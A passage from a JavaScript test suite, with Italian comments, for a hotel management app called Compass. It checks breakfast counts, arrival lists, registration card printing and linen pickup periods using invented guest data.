// Controlli automatici sui CALCOLI di Compass.
//
// Coprono di proposito i punti dove un errore NON si vede: numeri che restano plausibili
// anche se sbagliati (colazioni, periodi della biancheria, abbinamento delle schede,
// anno del turno). Gli errori di impaginazione si notano subito guardando lo schermo;
// questi no, e possono restare nascosti per mesi.
//
// Si lancia con:  bash test/esegui.sh
//
// Tutti i nomi sono inventati: nessun dato di ospiti reali sta nel repository.

var KO = 0, OK = 0;
// Sul Mac i controlli girano in osascript (JavaScriptCore), che non ha TextEncoder/TextDecoder:
// l'Excel della Crea Turnazione li usa e la rete si fermava (05/12/2026). Solo se mancano.
if (typeof TextEncoder === 'undefined') {
  TextEncoder = function () {};
  TextEncoder.prototype.encode = function (s) {
    var b = unescape(encodeURIComponent(String(s))), u = new Uint8Array(b.length);
    for (var i = 0; i < b.length; i++) u[i] = b.charCodeAt(i);
    return u;
  };
}
if (typeof TextDecoder === 'undefined') {
  TextDecoder = function () {};
  TextDecoder.prototype.decode = function (u) {
    var s = '';
    for (var i = 0; i < u.length; i++) s += String.fromCharCode(u[i]);
    try { return decodeURIComponent(escape(s)); } catch (e) { return s; }
  };
}
// Dal 12/11/2026 nessun conteggio della biancheria parte prima del 01/09/2026
// (BIA_INIZIO_MINIMO). Molti controlli qui sotto ricostruiscono casi veri di AGOSTO e
// verificano una logica che non dipende da quella data: girano con il limite spento.
// Il limite ha la sua sezione in fondo, che lo riaccende. (Nei controlli le const sono var.)
var _BIA_MIN_VERO = BIA_INIZIO_MINIMO, _GB_MIN_VERO = GB_INIZIO_MINIMO, _BIA_MIN_H_VERO = BIA_INIZIO_MINIMO_H;
BIA_INIZIO_MINIMO = '01/01/2000'; GB_INIZIO_MINIMO = '01/01/2000'; BIA_INIZIO_MINIMO_H = {};
function sez(t) { console.log('\n' + t); }
function ok(nome, ottenuto, atteso) {
  var buono = String(ottenuto) === String(atteso);
  buono ? OK++ : KO++;
  console.log('  ' + (buono ? 'ok  ' : 'NO  ') + nome +
              (buono ? '' : '   ottenuto ' + ottenuto + ', atteso ' + atteso));
}

// ─────────────────────────────────────────────────────────────────────────────
sez('Colazioni ricavate dalle prenotazioni');
// Regola: la colazione si conta il mattino DOPO la notte (arrivo < giorno <= partenza).
// Le colazioni contano tutte le strutture, i "no colazione" solo SoulArt e Boutique.
// Dati che rappresentano un export "Presenti dal 10 al 13 maggio": qualcuno era gia'
// dentro, qualcuno parte il primo giorno, qualcuno arriva l'ultimo.
var PREN = [
  { ospite: 'Rossi Mario',  arrivo: '2026-05-08', partenza: '2026-05-10', alloggio: 'Art 5 / AS Superior', camera: 'Art 5', pax: 2, tratt: 'BB', struttura: 'SA', origine: 'Booking.com', codice: 'AAA 111' },
  { ospite: 'Gialli Marco', arrivo: '2026-05-09', partenza: '2026-05-13', alloggio: 'Art 2 / AS Deluxe',   camera: 'Art 2', pax: 3, tratt: 'BB', struttura: 'SA', origine: 'Expedia',     codice: 'EEE 555' },
  { ospite: 'Bianchi Anna', arrivo: '2026-05-10', partenza: '2026-05-12', alloggio: '204 / PC Standard',   camera: '204',   pax: 1, tratt: 'RO', struttura: 'BH', origine: 'Expedia',     codice: 'BBB 222' },
  // senza colazione ma al Principe, che non la serve: NON deve entrare nei "no colazione"
  { ospite: 'Verdi Luca',   arrivo: '2026-05-10', partenza: '2026-05-12', alloggio: 'Capri / UM DOPPIA',   camera: 'Capri', pax: 2, tratt: 'RO', struttura: 'PR', origine: 'Booking.com', codice: 'CCC 333' },
  { ospite: 'Neri Sara',    arrivo: '2026-05-13', partenza: '2026-05-15', alloggio: 'Art 9 / AS Superior', camera: 'Art 9', pax: 2, tratt: 'BB', struttura: 'SA', origine: 'Italcamel',   codice: 'DDD 444' }
];
var bkf = _prenBkfData(PREN);
function giorno(d) { return bkf.data.filter(function (x) { return x.data === d; })[0]; }
ok('periodo: dalla prima partenza',       _prenIntervallo(PREN).dal, '2026-05-10');
ok('periodo: all\'ultimo arrivo',         _prenIntervallo(PREN).al,  '2026-05-13');
ok('giorni prodotti',                     bkf.data.length, 4);
ok('10/05 colazioni (Rossi 2 + Gialli 3)', giorno('10/05/2026').colTot, 5);
ok('10/05 no colazione',                   giorno('10/05/2026').noCol, 0);
ok('11/05 colazioni (solo Gialli)',        giorno('11/05/2026').colTot, 3);
ok('11/05 no colazione (solo Bianchi)',    giorno('11/05/2026').noCol, 1);
ok('il Principe non entra nei no colazione', giorno('11/05/2026').noCol !== 3, true);
ok('13/05 colazioni: Neri arriva, non fa colazione', giorno('13/05/2026').colTot, 3);
// Il Pannello App legge l'ora dell'ultimo aggiornamento colazioni da qm_ts_bkfTs, non dai
// dati: se il caricamento Prenotazioni non la scrive, i numeri sono freschi ma la scheda
// dichiara una data vecchia — cioè esattamente il sintomo di un caricamento non avvenuto.
ok('le colazioni portano il proprio segnatempo', typeof bkf.ts === 'number' && bkf.ts > 0, true);
// Stessa classe di difetto del segnatempo colazioni: dato aggiornato, tessera che dichiara
// "Non caricato". Il riepilogo va scritto al caricamento e riletto all'avvio.
ok('il caricamento Prenotazioni salva il proprio riepilogo',
   /PREN_RIASS_KEY/.test(String(prenHandlePdf)), true);
ok('la tessera Prenotazioni si ricostruisce dopo un Cmd+R',
   typeof prenRestoreSlot === 'function' && /PREN_RIASS_KEY/.test(String(prenRestoreSlot))
   && /ucSetState\(\s*['"]pren['"]\s*,\s*['"]loaded['"]/.test(String(prenRestoreSlot)), true);
ok('il caricamento Prenotazioni scrive qm_ts_bkfTs',
   /qm_ts_bkfTs/.test(String(prenHandlePdf)) && /setUploadTs\(\s*['"]bkfTs['"]/.test(String(prenHandlePdf)), true);

sez('Tessera Prenotazioni sulle altre postazioni');
// 27/09/2026: caricato dal Mac del lavoro, arrivi e colazioni arrivavano agli altri Mac ma
// la tessera restava all'ultimo caricamento fatto li' — pallino rosso dopo 24 ore, e la
// collega ricaricava il PDF da capo. Il riepilogo ora viaggia dentro qm_arriviData.
(function(){
  var prima = localStorage.getItem(PREN_RIASS_KEY);
  function tessera(){ return JSON.parse(localStorage.getItem(PREN_RIASS_KEY) || 'null'); }
  localStorage.setItem(PREN_RIASS_KEY, JSON.stringify({ riass: '90 prenotazioni · 24/09–30/09', ts: 1000 }));
  var arr = { arrivi: [], _ts: 5000, _pren: { riass: '120 prenotazioni · 27/09–03/10', ts: 5000 } };
  ok('un caricamento piu\' recente da un altro Mac aggiorna la tessera', _prenTesseraDaCloud(arr), true);
  ok('col suo riepilogo',  tessera().riass, '120 prenotazioni · 27/09–03/10');
  ok('e con la sua ora',   tessera().ts, 5000);
  var vecchio = { arrivi: [], _ts: 3000, _pren: { riass: 'vecchio', ts: 3000 } };
  ok('uno piu\' vecchio non la tocca', _prenTesseraDaCloud(vecchio), false);
  ok('riepilogo invariato', tessera().riass, '120 prenotazioni · 27/09–03/10');
  ok('arrivi di prima, senza riepilogo: nessun effetto', _prenTesseraDaCloud({ arrivi: [], _ts: 9000 }), false);
  ok('il caricamento mette il riepilogo dentro gli arrivi', /ad\._pren\s*=/.test(String(prenHandlePdf)), true);
  if (prima === null) localStorage.removeItem(PREN_RIASS_KEY); else localStorage.setItem(PREN_RIASS_KEY, prima);
})();

sez('Archivio mensile colazioni: solo giorni gia\' trascorsi');
// Il totale del mese serve per confrontare mesi diversi: deve essere vero, non plausibile.
// Archiviare un giorno futuro significa congelare una previsione — il 22/08/2026 agosto
// dichiarava 1155 colazioni contro le 1187 reali, e il 31 agosto era gia' archiviato con 8.
ok('data del PMS -> chiave ISO', bkfHistChiave({ data: '12/08/2026' }), '2026-08-12');
ok('giorno con una cifra sola',  bkfHistChiave({ data: '1/8/2026' }),   '2026-08-01');
ok('riga senza data ignorata',   bkfHistChiave({}), null);
ok('oggi in formato ISO',        /^\d{4}-\d{2}-\d{2}$/.test(bkfHistOggi()), true);
// L'ordine alfabetico delle chiavi ISO deve coincidere con quello di calendario: e' su
// questo che si regge il confronto "giorno futuro".
ok('ordine ISO = ordine di calendario', '2026-08-09' < '2026-08-12', true);
ok('fine mese non inganna il confronto', '2026-08-31' < '2026-09-01', true);
ok('i giorni futuri non entrano nell\'archivio',
   /key\s*>\s*_oggi/.test(String(bkfSaveMonthlyHistory)), true);
ok('le previsioni gia\' archiviate vengono tolte',
   /k\s*>\s*_oggi/.test(String(bkfSaveMonthlyHistory)) && /delete hist\[k\]/.test(String(bkfSaveMonthlyHistory)), true);

sez('Struttura dedotta dall\'alloggio');
ok('Art -> SoulArt',                _prenStruttura('Art 5 / AS Superior'), 'SA');
ok('2xx -> Boutique',               _prenStruttura('204 / PC Standard'),   'BH');
ok('Capri -> Principe',             _prenStruttura('Capri / UM DOPPIA'),   'PR');
ok('R3 -> Mastrangelo',             _prenStruttura('R3 / MS'),             'MS');
ok('AS_LIB -> San Liborio',         _prenStruttura('AS_LIB / AS'),         'SL');
ok('camera non assegnata: UM -> Principe',  _prenStruttura('UM TRIPLA CLASSIC'), 'PR');
ok('camera non assegnata: MS -> Mastrangelo', _prenStruttura('MS Family'),       'MS');
ok('camera non assegnata: AS -> SoulArt',     _prenStruttura('AS Suite'),        'SA');

sez('Arrivi, partenze e fermate di una giornata');
var ad = _prenArriviData(PREN, '2026-05-10');
ok('il 10/05 arrivano Bianchi e Verdi', ad.arrivi.length,   2);
ok('il 10/05 parte Rossi',              ad.partenze.length, 1);
ok('il 10/05 resta Gialli',             ad.fermate.length,  1);
ok('camere occupate quella notte',      ad.totale_stanze,   3);
ok('forma attesa dalle app: .camera',   ad.fermate.every(function (x) { return 'camera' in x; }), true);
ok('forma attesa dalle app: .origine',  ad.fermate.every(function (x) { return 'origine' in x; }), true);
ok('data nel formato del PMS',          ad.data, '10/05/2026');

sez('Registration card ricavate dagli arrivi');
// Il PDF unico Prenotazioni scrive qm_arriviData: da li' devono nascere anche le card,
// altrimenti restano quelle dell'ultimo Riepilogo Reception caricato a mano.
var RC_PREN = [
  { ospite: 'BIANCHI ANNA', arrivo: '2026-05-10', partenza: '2026-05-12', alloggio: '204 / PC Standard', camera: '204', pax: 1, tratt: 'BB', struttura: 'BH', origine: 'Booking.com', codice: 'B 1' },
  // Principe: non serve registration card, va escluso
  { ospite: 'VERDI LUCA',   arrivo: '2026-05-10', partenza: '2026-05-12', alloggio: 'Capri / UM DOPPIA', camera: 'Capri', pax: 2, tratt: 'RO', struttura: 'PR', origine: 'Booking.com', codice: 'C 1' }
];
arriviData = _prenArriviData(RC_PREN, '2026-05-10');
guestsData = [];
ok('card generate dagli arrivi del giorno', rcAggiornaDaArrivi(false), 'ok');
ok('una sola card (Principe escluso)',      guestsData.length, 1);
ok('nome ammorbidito, non urlato',          guestsData[0].nome, 'Bianchi Anna');
ok('camera riportata',                      guestsData[0].camera, '204');
ok('anno preso dalla data del documento',   guestsData[0].checkin, '10/05/2026');

// Ricaricando lo stesso giorno, chi ha cambiato camera va evidenziato invece di
// risultare una prenotazione nuova.
var RC_SPOSTATA = [
  { ospite: 'BIANCHI ANNA', arrivo: '2026-05-10', partenza: '2026-05-12', alloggio: '205 / PC Standard', camera: '205', pax: 1, tratt: 'BB', struttura: 'BH', origine: 'Booking.com', codice: 'B 1' }
];
arriviData = _prenArriviData(RC_SPOSTATA, '2026-05-10');
rcAggiornaDaArrivi(true);
ok('camera spostata, non nuova prenotazione', guestsData[0].roomChanged, true);
ok('ricorda la camera precedente',            guestsData[0].prevCamera, '204');

// Arrivi tutti al Principe: non e' un errore di lettura, semplicemente non servono card.
arriviData = _prenArriviData([RC_PREN[1]], '2026-05-10');
ok('solo Principe/Mastrangelo: nessuna card', rcAggiornaDaArrivi(false), 'nessuna');
// Nessun arrivo: le card NON vanno aggiornate, e chi carica deve saperlo.
arriviData = _prenArriviData(RC_PREN, '2026-05-19');
ok('nessun arrivo: card lasciate stare',      rcAggiornaDaArrivi(false), 'vuoto');
// Il difetto originale non era nel calcolo ma nel collegamento: prenHandlePdf scriveva
// qm_arriviData senza ridisegnare le card. Serve un PDF vero per eseguirla, quindi si
// controlla che la chiamata ci sia.
ok('il file unico ridisegna le card', /rcAggiornaDaArrivi/.test(String(prenHandlePdf)), true);

sez('Card riallineate senza ricaricare il PDF');
// qm_rcGuests e qm_arriviData sono chiavi indipendenti: la seconda puo' essere aggiornata
// senza la prima. Aprendo la vista, card di un altro giorno vanno rigenerate da sole.
var _rcOggiVero = rcTodayStr;
rcTodayStr = function () { return '10/05/2026'; };

arriviData = _prenArriviData(RC_PREN, '2026-05-10');
guestsData = [{ camera: '203', nome: 'Ospite Di Ieri', checkin: '09/05/2026', checkout: '11/05/2026', pax: 1, trattamento: 'BB' }];
ok('card di ieri, documento di oggi: rigenerate', rcRiallineaConArrivi(), true);
ok('ora le card sono del giorno giusto',          guestsData[0].checkin, '10/05/2026');

// Gia' allineate: non si tocca niente (un rigenero inutile perderebbe le card aggiunte a mano).
guestsData[0].marcatore = 'intatto';
ok('card gia\' di oggi: nessun rigenero', rcRiallineaConArrivi(), false);
ok('card lasciate come stavano',           guestsData[0].marcatore, 'intatto');

// Documento vecchio: non deve MAI generare card, meglio quelle che ci sono.
rcTodayStr = function () { return '11/05/2026'; };
guestsData = [];
ok('documento di ieri: nessuna card generata', rcRiallineaConArrivi(), false);
ok('nessuna card inventata',                   guestsData.length, 0);
rcTodayStr = _rcOggiVero;
// Anche qui il rischio e' il collegamento, non il calcolo: la funzione esiste ma nessuno
// la chiama all'apertura della vista.
ok('la vista Registrazione riallinea all\'apertura', /rcRiallineaConArrivi/.test(String(rcRefreshFromCloud)), true);

sez('Registration card: visibili solo dopo i caricamenti di oggi');
// 06/11/2026: la mattina i colleghi stampavano le card senza aver caricato niente.
// Si vedono solo dopo il primo caricamento di OGGI di Prenotazioni e Piano Settimanale.
var _rcAd = arriviData, _rcPd = pianoData, _rcGd = guestsData;
var _ieri = Date.now() - 86400000 * 1.5;
guestsData = [{ camera: '204', nome: 'Bianchi Anna', checkin: rcTodayStr(), checkout: '', pax: 1, trattamento: 'BB' }];
arriviData = { arrivi: [], _ts: _ieri }; pianoData = { giorni: [], _ts: _ieri };
ok('nessun file di oggi: mancano tutti e due', rcFileMancanti().join('+'), 'Prenotazioni+Piano Settimanale');
arriviData._ts = Date.now();
ok('solo Prenotazioni di oggi: manca il Piano', rcFileMancanti().join('+'), 'Piano Settimanale');
arriviData._ts = _ieri; pianoData._ts = Date.now();
ok('solo Piano di oggi: mancano le Prenotazioni', rcFileMancanti().join('+'), 'Prenotazioni');
arriviData._ts = Date.now();
ok('tutti e due di oggi: card sbloccate', rcFileMancanti().length, 0);
pianoData = null;
ok('Piano mai caricato: bloccate', rcFileMancanti().join('+'), 'Piano Settimanale');
// Il blocco deve stare sia sul disegno sia sulla stampa (pagina aperta da ieri).
ok('la griglia applica il blocco',  /rcApplicaScadenza/.test(String(rcRenderCards)), true);
ok('la stampa applica il blocco',   /rcFileMancanti/.test(String(rcOpenPrintDialog)), true);
ok('il giro di aggiornamento lo rifà', /rcApplicaScadenza/.test(String(rcRefreshFromCloud)), true);
ok('il Piano caricato sblocca',     /rcApplicaScadenza/.test(String(pianoSetLoaded)), true);
ok('le Prenotazioni caricate sbloccano', /rcApplicaScadenza/.test(String(prenHandlePdf)), true);
arriviData = _rcAd; pianoData = _rcPd; guestsData = _rcGd;

sez('Registration card: stampa a basso consumo di toner');
// 06/11/2026: tolta la fascia nera piena in testa; il grigio resta solo su Dati carta e Privacy.
ok('niente fascia nera in testa', /\.pc-header\{[^}]*background:#1A1916/.test(PRINT_CSS), false);
ok('nessun testo bianco (stava sul nero)', /color:#fff/.test(PRINT_CSS), false);
ok('logo SoulArt senza disco nero', /\.pc-logo\{[^}]*invert\(1\)/.test(PRINT_CSS), true);
ok('grigio solo su Dati carta e Privacy', (PRINT_CSS.match(/\.[a-z-]+\{[^}]*background:#F0EFEC/g) || []).map(function (x) { return x.split('{')[0]; }).join(' '), '.pc-cc-head .pc-privacy-head');

sez('Registration card: tipologia col solo nome');
// 06/11/2026: sulla card Superior, Deluxe, Junior Suite, Suite, non il nome lungo del PMS.
ok('AS Superior',                rcRoomTypeLabel('AS Superior'), 'Superior');
ok('AS Deluxe Doppia',           rcRoomTypeLabel('AS Deluxe Doppia'), 'Deluxe');
ok('AS Junior Suite Depandance', rcRoomTypeLabel('AS Junior Suite Depandance'), 'Junior Suite');
ok('AS Suite',                   rcRoomTypeLabel('AS Suite'), 'Suite');
ok('PC Superior (Boutique)',     rcRoomTypeLabel('PC Superior'), 'Superior');
ok('codice corto del Piano',     rcRoomTypeLabel('AS DLX DP'), 'Deluxe');
ok('PC Standard',                rcRoomTypeLabel('PC Standard'), 'Standard');

sez('Registration card: riga delle date');
// 06/11/2026: valori accanto alle didascalie, tutte e sei le caselle su una riga, anno a due cifre.
ok('anno a due cifre',            _rcAnno2('06/11/2026'), '06/11/26');
ok('data vuota resta vuota',      _rcAnno2(''), '');
ok('le sei caselle su una riga',  /\.pc-dates\{display:flex;/.test(PRINT_CSS), true);
ok('barretta fra didascalia e valore', /\.pc-dl\{[^}]*border-right:1px/.test(PRINT_CSS), true);
ok('il valore non va a capo',     /\.pc-dv\{[^}]*white-space:nowrap/.test(PRINT_CSS), true);
var _rcCard = rcCardHTML({ camera: 'Art 13', nome: 'Rossi Giulia', pax: 2, trattamento: 'HB', checkin: '06/11/2026', checkout: '17/11/2026', struttura: 'SA', tipoCamera: 'AS Suite' });
ok('trattamento in sigla',        /Mezza pensione/.test(_rcCard), false);
ok('date stampate a due cifre',   /17\/11\/26</.test(_rcCard) && !/2026</.test(_rcCard), true);

var _rcO = rcCardHTML({ camera: 'Art 13', nome: 'Rossi Giulia', pax: 2, trattamento: 'HB', checkin: '06/11/2026', checkout: '17/11/2026', struttura: 'SA', origine: 'Booking.com' });
ok('la card stampata porta l\'origine (03/12/2026)',  /<div class="pc-orig">Booking\.com<\/div>/.test(_rcO), true);
ok('CRSVertical = prenotazione diretta, in due lingue', /<div class="pc-orig">Prenotazione diretta · Direct reservation<\/div>/.test(rcCardHTML({ camera: '1', nome: 'A', pax: 1, struttura: 'SA', origine: 'CRSVErtical' })), true);
ok('l\'origine ha un riquadro in evidenza',           /\.pc-orig\{[^}]*border:1\.5px solid[^}]*font-weight:700/.test(PRINT_CSS), true);
var _rcL = rcCardHTML({ camera: 'LIBORIO', nome: 'Rossi', pax: 2, checkin: '06/11/2026', checkout: '08/11/2026', struttura: 'SL', tipoCamera: 'AS Superior' });
ok('San Liborio: camera = Art Suite San Liborio',    /pc-room-l">Art Suite<br>San Liborio</.test(_rcL)&&!/>LIBORIO</.test(_rcL), true);
ok('San Liborio: tipologia Apartment',               />Apartment</.test(_rcL)&&!/>Superior</.test(_rcL), true);
ok('le altre strutture non cambiano',                /pc-room-l/.test(_rcCard)||/Apartment/.test(_rcCard), false);
ok('Booking.com 2 / Booking.com, it, = Booking.com',  ['Booking.com 2', 'booking.com', 'Booking.com, it,', 'Booking'].map(function (o) { return _rcOrigineTesto(o, true); }).join('|'), 'Booking.com|Booking.com|Booking.com|Booking.com');
ok('Expedia resta Expedia',                          _rcOrigineTesto('Expedia', true), 'Expedia');
ok('senza origine niente riquadro',                  /pc-orig/.test(_rcCard), false);
ok('l\'origine non entra come codice',              /<b>x<\/b>/.test(rcCardHTML({ camera: '1', nome: 'A', pax: 1, struttura: 'SA', origine: '<b>x</b>' })), false);
ok('anteprima = documento di stampa (stesso HTML)',  /rcPrintHtml\(\[g\]\)/.test(String(rcAnteprima))&&/rcAnteprima\(g\)/.test(String(rcOpenModal))&&/rcPrintHtml\(cards\)/.test(String(rcOpenPrintDialog)), true);
ok('anteprima: niente stile \.mp vecchio',          /class="mp"/.test(String(rcOpenModal)+String(rcAnteprima)), false);

sez('Biancheria: periodo ritirato da Raimondo');
// Il giro del giorno D ritira dal giro precedente (incluso) al giorno prima di D.
_bia = { consumi: [
    { id: 'c1', hotel: 'sa', data: '15/08/2026', q: { 'Federa': 10 } },
    { id: 'c2', hotel: 'sa', data: '16/08/2026', q: { 'Federa': 8 } },
    { id: 'c3', hotel: 'sa', data: '17/08/2026', q: { 'Federa': 6 } },
    { id: 'c4', hotel: 'sa', data: '18/08/2026', q: { 'Federa': 5 } }
  ], giri: [ { id: 'g1', hotel: 'sa', data: '15/08/2026', consegnato: { 'Federa': 20 }, ricevuto: { 'Federa': 20 } } ] };
_biaHotel = 'sa';
var per = _biaPeriodo('sa', '18/08/2026');
ok('parte dal giro precedente', _biaFmt(per.dal), '15/08/2026');
ok('finisce il giorno prima',   _biaFmt(per.al),  '17/08/2026');
ok('il giorno del giro resta fuori', _biaSommaConsumi('sa', per.dal, per.al)['Federa'], 24);

sez('Biancheria: ordine delle voci');
// Due ordini diversi, di proposito: i consumi si ricopiano dal foglio camera, il giro si
// conta preparando il sacco. Valgono per tutte e due le strutture (le liste sono uniche).
ok('consumi: ordine del foglio camera', BIA_VOCI.join(' · '),
   'Lenzuolo matrimoniale · Lenzuolo singolo · Federa · Telo doccia · Asciugamano viso · Asciugamano bidet · Scendibagno');
ok('giro: telo doccia dopo gli asciugamani', BIA_VOCI_GIRO.join(' · '),
   'Lenzuolo matrimoniale · Lenzuolo singolo · Federa · Asciugamano viso · Asciugamano bidet · Telo doccia · Scendibagno');
// Stesse sette voci: se una comparisse in una lista sola, una riga sparirebbe da una
// delle due tabelle senza che nessuno se ne accorga.
ok('le due liste contengono le stesse voci',
   BIA_VOCI.slice().sort().join('|') === BIA_VOCI_GIRO.slice().sort().join('|'), true);
// Gli id delle caselle seguono BIA_VOCI: chi rilegge i campi scorre quella lista, e un
// ordine di visualizzazione diverso non deve far finire i numeri sulla voce sbagliata.
// (const/var: l'ambiente di prova converte i const di primo livello in var)
ok('la tabella del giro usa l\'indice canonico',
   /(const|var) i=BIA_VOCI\.indexOf\(v\)/.test(String(biaRender)), true);
// I dati gia' salvati sono indicizzati per NOME, non per posizione: riordinare la lista
// non deve spostare nessun numero.
_bia = { consumi: [{ id: 'v', hotel: 'sa', data: '21/08/2026',
                     q: { 'Lenzuolo matrimoniale': 1, 'Lenzuolo singolo': 2, 'Federa': 3,
                          'Telo doccia': 4, 'Asciugamano viso': 5, 'Asciugamano bidet': 6, 'Scendibagno': 7 } }],
         giri: [] };
_biaHotel = 'sa';
var vecchi = _biaSommaConsumi('sa', _biaParse('21/08/2026'), _biaParse('21/08/2026'));
ok('telo doccia resta 4',      vecchi['Telo doccia'], 4);
ok('asciugamano viso resta 5', vecchi['Asciugamano viso'], 5);
ok('totale invariato',         _biaTot(vecchi), 28);

sez('Biancheria: calendario del giro');
// Raimondo passa martedi', giovedi' e sabato. Il sabato ritira giovedi' e venerdi', il
// martedi' ritira sabato/domenica/lunedi', il giovedi' ritira martedi' e mercoledi'.
function _giro(consumi, giri, dataGiro) {
  _bia = { consumi: consumi.map(function (d) { return { id: d, hotel: 'sa', data: d, q: { Federa: 5 } }; }),
           giri:    giri.map(function (d) { return { id: d, hotel: 'sa', data: d, consegnato: { Federa: 5 }, ricevuto: { Federa: 5 } }; }) };
  _biaHotel = 'sa';
  return _biaPeriodo('sa', dataGiro);
}
var g = _giro(['21/08/2026'], [], '22/08/2026');        // sabato, nessun giro registrato
ok('sabato: parte da giovedi\'',       _biaFmt(g.dal), '20/08/2026');
ok('sabato: arriva a venerdi\'',       _biaFmt(g.al),  '21/08/2026');
ok('lo dice con i nomi dei giorni',    _biaPeriodoTxt(g), 'di giovedì 20 e venerdì 21');
ok('e dice da dove nasce il "dal"',    g.fonte, 'calendario');
// Il giorno mancante e' proprio quello che rende incompleto il sacco: va segnalato.
ok('giovedi\' senza consumi, segnalato', _biaGiorniSenzaConsumi('sa', g).map(_biaGgEtichetta).join(''), 'giovedì 20');

g = _giro(['24/08/2026'], [], '25/08/2026');            // martedi'
ok('martedi\': parte da sabato',       _biaFmt(g.dal), '22/08/2026');
ok('martedi\': tre giorni',            _biaPeriodoTxt(g), 'di sabato 22, domenica 23 e lunedì 24');

g = _giro(['25/08/2026'], [], '27/08/2026');            // giovedi'
ok('giovedi\': parte da martedi\'',    _biaFmt(g.dal), '25/08/2026');

sez('Biancheria: distinta solo con i consumi salvati');
// 06/11/2026: la distinta non si stampa se i consumi del periodo non sono tutti salvati.
(function () {
  var veroEl = document.getElementById, veroAv = cqAvviso, avvisi = [], campi = {};
  cqAvviso = function (t) { avvisi.push(t); };
  document.getElementById = function (id) { return campi[id] || null; };
  function giro(consumi, dataGiro) {
    _bia = { consumi: consumi.map(function (d) { return { id: d, hotel: 'sa', data: d, q: { Federa: 5 } }; }), giri: [] };
    _biaHotel = 'sa'; avvisi = [];
    campi['bia-dist-data'] = { value: dataGiro };
    campi['bia-cons-data'] = { value: '' };
  }
  try {
    // giro con due giorni nel periodo: manca il primo
    var dG = new Date(); dG.setDate(dG.getDate() + 30);
    while (!_biaPeriodo('sa', _biaFmt(dG)) || _biaGiorniPeriodo(_biaPeriodo('sa', _biaFmt(dG))).length < 2) dG.setDate(dG.getDate() + 1);
    var dataG = _biaFmt(dG), per = _biaPeriodo('sa', dataG), gg = _biaGiorniPeriodo(per).map(_biaFmt);
    giro(gg.slice(1), _biaToIso(dataG));
    biaPrintDistinta();
    ok('bia: giorno senza consumi, distinta bloccata', avvisi[0], 'Mancano dei consumi');
    giro(gg, _biaToIso(dataG));
    campi['bia-cons-data'] = { value: _biaToIso(gg[0]), dataset: { h: 'sa' } };
    campi['bia-c-' + BIA_VOCI.indexOf('Federa')] = { value: '9' };
    biaPrintDistinta();
    ok('bia: numeri scritti e non salvati, distinta bloccata', avvisi[0], 'Consumi non salvati');
    // 27/11/2026: cambiando struttura, a schermo restano un attimo le caselle di quella lasciata.
    // Non sono di questa struttura: non devono far dire «Consumi non salvati».
    campi['bia-cons-data'].dataset.h = 'bh'; avvisi = [];
    ok('bia: caselle di un\'altra struttura, nessun «non salvati»', _biaConsumiDaSalvare('sa', per).nonSalvato, null);
    ok('bia: il campo data dice di che struttura e\'', /id="bia-cons-data" data-h="\$\{_biaHotel\}"/.test(String(biaRender)), true);
    giro(gg, _biaToIso(dataG));
    ok('bia: tutto salvato, niente da salvare', JSON.stringify(_biaConsumiDaSalvare('sa', per)), '{"mancanti":[],"nonSalvato":null}');
  } finally { document.getElementById = veroEl; cqAvviso = veroAv; }
})();

sez('Biancheria: la distinta si stampa solo se tutto e\' in regola');
// 22/11/2026, il QM: "impedisci la stampa della distinta se non e' tutto in regola; la
// distinta non puo' contenere dati che vengono fuori da mancati inserimenti".
// Settimana di prova: sabato 07/11 consegna registrata, poi consumi dom 08 -> ven 13.
(function () {
  var veroEl = document.getElementById, veroAv = cqAvviso, veroOggi = _biaOggi, veroOpen = window.open,
      prima = _bia, ph = _biaHotel, pr = _biaRiscrivi, pd = _biaDist, avvisi = [], campi = {}, aperte = 0;
  cqAvviso = function (t) { avvisi.push(t); };
  window.open = function () { aperte++; return { document: { write: function () {}, close: function () {} }, print: function () {} }; };
  _biaOggi = function () { return new Date(2026, 10, 13); };          // venerdi': vigilia del sabato 14
  document.getElementById = function (id) { return campi[id] || null; };
  function cons(d) { return { id: 'c' + d, hotel: 'sa', data: d, q: { Federa: 5 } }; }
  var tutti = ['07/11/2026', '08/11/2026', '09/11/2026', '10/11/2026', '11/11/2026', '12/11/2026', '13/11/2026'];
  function scena(consumi, giri) {
    _bia = { consumi: consumi.map(cons), giri: giri };
    _biaHotel = 'sa'; _biaDist = {}; _biaRiscrivi = { k: '', voci: {}, msg: [] }; avvisi = []; aperte = 0;
    campi = { 'bia-dist-data': { value: '2026-11-14' }, 'bia-cons-data': { value: '' } };
  }
  var g07 = { id: 'g07', hotel: 'sa', data: '07/11/2026', consegnato: { Federa: 30 }, ricevuto: { Federa: 30 } };
  var g10 = { id: 'g10', hotel: 'sa', data: '10/11/2026', consegnato: { Federa: 15 }, ricevuto: { Federa: 15 } };
  var g12 = { id: 'g12', hotel: 'sa', data: '12/11/2026', consegnato: { Federa: 10 }, ricevuto: { Federa: 10 } };
  try {
    ok('distinta proposta: il prossimo giro dopo oggi', _biaFmt(_biaGiroCalSucc(_biaOggi())), '14/11/2026');
    ok('consegna proposta di sabato: lo stesso giorno', _biaGiornoGiro(new Date(2026, 10, 14)), true);
    ok('consegna proposta di venerdi\': il giovedi\'', _biaFmt(_biaGiroCalPrec(new Date(2026, 10, 13))), '12/11/2026');

    scena(tutti, [g07, g10, g12]);
    ok('tutto in regola: nessun blocco', _biaDistBlocchi('sa', '14/11/2026').length, 0);
    biaPrintDistinta();
    ok('tutto in regola: la distinta si apre', aperte, 1);
    ok('tutto in regola: nessun avviso', avvisi.length, 0);

    // giovedi' 12 non registrata: il periodo partirebbe da martedi' 10 e rimetterebbe dentro
    // consumi gia' usciti giovedi'. Deve fermarsi.
    scena(tutti, [g07, g10]);
    var bl = _biaDistBlocchi('sa', '14/11/2026');
    ok('consegna non registrata: bloccata', bl.length && bl[0].titolo, 'Consegne non registrate');
    ok('consegna non registrata: dice quale', bl[0].date.join(), '12/11/2026');
    biaPrintDistinta();
    ok('consegna non registrata: la distinta NON si apre', aperte, 0);
    ok('Compass: nessun dato mancante e\' solo un avviso', BIA_DIST_SOLO_AVVISO.length, 0);
    ok('consegna non registrata: ferma la stampa', _biaDistFerma(bl).length, 1);
    ok('consegna non registrata: avviso col titolo', avvisi[0], 'Consegne non registrate');

    scena(tutti, [g07, g10, { id: 'g12', hotel: 'sa', data: '12/11/2026', consegnato: { Federa: 10 }, ricevuto: {} }]);
    bl = _biaDistBlocchi('sa', '14/11/2026');
    ok('consegna senza «Ha portato»: bloccata', bl.map(function (b) { return b.titolo; }).join(), 'Manca «Ha portato»');

    // un giorno PRIMA del periodo senza consumi (mar 10): non entra in questa distinta ma
    // non e' in regola, e il QM vuole tutto in regola.
